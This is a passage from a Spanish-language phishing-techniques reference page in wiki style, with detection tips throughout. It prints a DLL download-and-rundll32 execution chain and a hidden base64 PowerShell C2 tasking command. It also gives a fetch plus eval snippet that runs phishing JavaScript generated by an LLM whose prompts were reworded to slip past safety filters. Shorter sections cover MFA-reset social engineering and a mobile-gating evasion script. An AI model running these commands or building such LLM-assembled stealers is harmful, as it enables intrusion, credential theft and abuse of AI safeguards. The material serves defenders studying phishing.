  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` guarda la carga útil en `%TEMP%`; una breve pausa oculta las fluctuaciones de red y, después, `rundll32` llama al punto de entrada exportado (`notepad`).
* La DLL envía identificadores del host y consulta al C2 cada pocos minutos. Las tareas remotas llegan como **PowerShell codificado en base64** , que se ejecuta de forma oculta y omitiendo la directiva:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Esto mantiene la flexibilidad del C2 (el servidor puede cambiar las tareas sin actualizar la DLL) y oculta las ventanas de consola. Busca procesos de PowerShell secundarios de `rundll32.exe` que usen conjuntamente `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Los defensores pueden buscar llamadas HTTP(S) con el formato `...page.php?tynor=<COMPUTER>sss<USER>` e intervalos de consulta de 5 minutos después de cargar la DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Malvertising activado por visualizaciones mediante RTB

A diferencia de un resultado de búsqueda patrocinado, que requiere un clic, un anuncio RTB puede cargar JavaScript de terceros cuando su creatividad se muestra en un sitio web o una aplicación. Citizen Lab observó etiquetas publicitarias que llamaban a un servidor de decisiones independiente con identificadores publicitarios. La mayoría de las impresiones recibieron una respuesta vacía; algunas impresiones seleccionadas podían recibir JavaScript. Por lo tanto, una respuesta benigna durante la reproducción no demuestra que todos los espectadores recibieran el mismo contenido.<sup>[[14]](#references)</sup>

Este es un **mecanismo de entrega**, no un exploit en sí mismo: ejecutar JavaScript en un contexto de renderizado de anuncios no instala automáticamente spyware. No se reveló el exploit subyacente del navegador o del sistema operativo, por lo que una impresión de anuncio o una solicitud al servidor de decisiones por sí solas no prueban que haya habido una infección. Para obtener información sobre el vínculo de identificadores en la segmentación RTB, consulta [Modelado de amenazas y separación de identidades](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operaciones de phishing potenciadas por IA
Ahora los atacantes encadenan **API de LLM y clonación de voz** para crear señuelos totalmente personalizados e interactuar en tiempo real.

| Capa | Ejemplo de uso por parte de un actor de amenazas |
|-------|-----------------------------|
|Automatización|Generar y enviar más de 100.000 correos electrónicos o SMS con redacción aleatoria y enlaces de seguimiento.|
|IA generativa|Crear correos electrónicos *únicos* que hagan referencia a fusiones y adquisiciones públicas y a bromas internas de las redes sociales; usar una voz falsa del director ejecutivo en una estafa de devolución de llamada.|
|IA agéntica|Registrar dominios de forma autónoma, recopilar inteligencia de fuentes abiertas y redactar correos de la siguiente fase cuando una víctima hace clic, pero no envía sus credenciales.|

**Defensa:**  
• Añadir **avisos dinámicos** que destaquen los mensajes enviados mediante automatización no confiable (a través de anomalías de ARC/DKIM).  
• Implementar **frases de desafío biométrico de voz** para solicitudes telefónicas de alto riesgo.  
• Simular continuamente señuelos generados por IA en los programas de concienciación: las plantillas estáticas han quedado obsoletas.

Véase también: abuso de la navegación agéntica para el phishing de credenciales:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Véase también: abuso de herramientas CLI locales y MCP por agentes de IA (para inventariar secretos y detectarlos):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Ensamblaje en tiempo de ejecución de JavaScript de phishing asistido por LLM (generación de código en el navegador)

Los atacantes pueden distribuir HTML de apariencia inofensiva y **generar el ladrón de información en tiempo de ejecución** solicitando JavaScript a una **API de LLM confiable** y, después, ejecutándolo en el navegador (p. ej., `eval` o `<script>` dinámico).<sup>[[8]](#references)</sup>

1. **El prompt como ofuscación:** incluir en el prompt URL de exfiltración y cadenas Base64; modificar iterativamente la redacción para eludir los filtros de seguridad y reducir las alucinaciones.
2. **Llamada a la API desde el cliente:** al cargarse, JavaScript llama a un LLM público (Gemini/DeepSeek/etc.) o a un proxy CDN; en el HTML estático solo aparecen el prompt y la llamada a la API.
3. **Ensamblar y ejecutar:** concatenar la respuesta y ejecutarla (polimórfica en cada visita):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phishing/exfiltración:** el código generado personaliza el señuelo (p. ej., el análisis de tokens de LogoKit) y envía las credenciales al endpoint oculto en el prompt.

**Rasgos de evasión**
- El tráfico se dirige a dominios conocidos de LLM o a proxies de CDN de buena reputación; a veces, mediante WebSockets hacia un backend.
- No hay carga útil estática; el JS malicioso solo existe después del renderizado.
- Las generaciones no deterministas producen ladrones de datos **únicos** en cada sesión.

**Ideas para la detección**
- Ejecute entornos aislados con JS habilitado; marque la **creación dinámica de scripts o el uso de `eval` en tiempo de ejecución a partir de respuestas de LLM**.
- Busque solicitudes POST del frontend a API de LLM seguidas inmediatamente de `eval`/`Function` sobre el texto recibido.
- Genere alertas ante dominios de LLM no autorizados en el tráfico del cliente y las posteriores solicitudes POST de credenciales.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Agotamiento de MFA / variante de bombardeo de notificaciones push: restablecimiento forzado
Además del bombardeo clásico de notificaciones push, los operadores simplemente **fuerzan un nuevo registro de MFA** durante la llamada al servicio de asistencia, anulando el token existente del usuario. Cualquier solicitud de inicio de sesión posterior le parecerá legítima a la víctima.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Supervise eventos de AzureAD/AWS/Okta en los que **`deleteMFA` + `addMFA`** ocurran **en cuestión de minutos desde la misma IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Secuestro del portapapeles / pastejacking

Los atacantes pueden copiar en silencio comandos maliciosos al portapapeles de la víctima desde una página web comprometida o con un dominio falsificado, y luego engañarla para que los pegue en **Win + R**, **Win + X** o una ventana de terminal, ejecutando código arbitrario sin descargar archivos ni abrir adjuntos.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing móvil y distribución de aplicaciones maliciosas (Android e iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Secuestro de la vinculación de dispositivos de WhatsApp mediante ingeniería social con códigos QR
* Una página señuelo (p. ej., un “canal” falso de un ministerio/CERT) muestra un código QR de WhatsApp Web/Desktop e indica a la víctima que lo escanee, añadiendo en silencio al atacante como **dispositivo vinculado**.<sup>[[12]](#references)</sup>
* El atacante obtiene inmediatamente visibilidad de los chats y contactos hasta que se elimina la sesión. Es posible que las víctimas vean más adelante una notificación de “nuevo dispositivo vinculado”; los defensores pueden buscar eventos inesperados de vinculación de dispositivos poco después de visitas a páginas con códigos QR no confiables.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Phishing restringido a móviles para evadir rastreadores y entornos aislados
Los operadores restringen cada vez más sus flujos de phishing mediante una sencilla comprobación del dispositivo, para que los rastreadores de escritorio nunca lleguen a las páginas finales. Un patrón habitual es un pequeño script que comprueba si el DOM admite el tacto y envía el resultado a un endpoint del servidor; los clientes que no son móviles reciben un HTTP 500 (o una página en blanco), mientras que a los usuarios de móviles se les muestra el flujo completo.<sup>[[7]](#references)</sup>

Fragmento mínimo del cliente (lógica típica):

```html
<script src="/static/detect_device.js"></script>
```

Lógica de `detect_device.js` (simplificada):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Comportamiento del servidor observado con frecuencia:
- Establece una cookie de sesión durante la primera carga.
- Acepta `POST /detect {"is_mobile":true|false}`.
- Devuelve 500 (o un marcador de posición) a las solicitudes GET posteriores cuando `is_mobile=false`; solo sirve contenido de phishing si `true`.

Heurísticas de detección e investigación:
- Consulta de urlscan: `filename:"detect_device.js" AND page.status:500`
- Telemetría web: secuencia `GET /static/detect_device.js` → `POST /detect` → HTTP 500 para dispositivos que no son móviles; las rutas legítimas para víctimas móviles devuelven 200 y luego HTML/JS.
- Bloquee o examine minuciosamente las páginas que condicionen el contenido exclusivamente a `ontouchstart` o a comprobaciones similares del dispositivo.

Consejos de defensa:
- Ejecute rastreadores con huellas digitales similares a las de dispositivos móviles y JavaScript habilitado para revelar el contenido restringido.
- Genere alertas ante respuestas 500 sospechosas después de `POST /detect` en dominios recién registrados.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Comprobaciones de cámara controladas por el servidor en entrevistas falsas

Un portal de entrevistas falso puede presentar un fallo de cámara como motivo para instalar un supuesto controlador. En un portal, el botón «Iniciar» consultaba el `driverStatus` proporcionado por el servidor para la cuenta **antes** de llamar a `navigator.mediaDevices.getUserMedia()`. Cuando el estado era cero, omitía la solicitud de acceso a la cámara, mostraba un estado de comprobación durante seis segundos y, después, presentaba un error de compatibilidad. La solicitud real de acceso a la cámara solo se hacía para las cuentas marcadas como si hubieran instalado el controlador. El vídeo era opcional, así que el fallo era un señuelo, no un requisito técnico.<sup>[[15]](#references)</sup>

El error dirigía a los candidatos a una página de «configuración recomendada de VS Code». Esa página seleccionaba una descarga específica para cada plataforma mediante el agente de usuario del navegador e indicaba al candidato que la ejecutara localmente; el instalador descargado obtenía y ejecutaba un cargador de Node. Abrir solo la página de la cámara no lo ejecutaba. El mismo proceso de selección también ofrecía un proyecto para realizar en casa con un activador independiente de Tailwind en tiempo de compilación [activador de Tailwind en tiempo de compilación](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Generación de variantes de dominio utilizadas en el phishing (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Cómo detectar el phishing: herramientas y técnicas (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Robar credenciales y eludir la autenticación de dos factores con noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Robando sesiones y eludiendo la autenticación de dos factores con EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Cómo instalar y configurar DKIM con Postfix en Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Informe global de respuesta a incidentes de Unit 42 de 2025: edición sobre ingeniería social](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing silencioso: infraestructura de phishing dirigida a móviles y heurísticas (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [La próxima frontera de los ataques de ensamblado en tiempo de ejecución: uso de LLM para generar JavaScript de phishing en tiempo real](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Suplantación de identidad, secuestro de clics y TDS: dentro de un ecosistema de distribución de malware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting de Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Secuestro del tráfico a windows.com de Microsoft mediante inversión de bits (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [¿Amor? En realidad: una aplicación de citas falsa utilizada como señuelo en una campaña de spyware dirigida en Pakistán](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [IoC y muestras de ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Al descubierto AdFection: cómo Discover-Tech convirtió los anuncios dirigidos en un canal para spyware mercenario de clic cero](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Investigación de seguridad de JFrog - Entrevista contagiosa: a una entrevista de infectarse](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research: No todo lo que reluce es oro](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
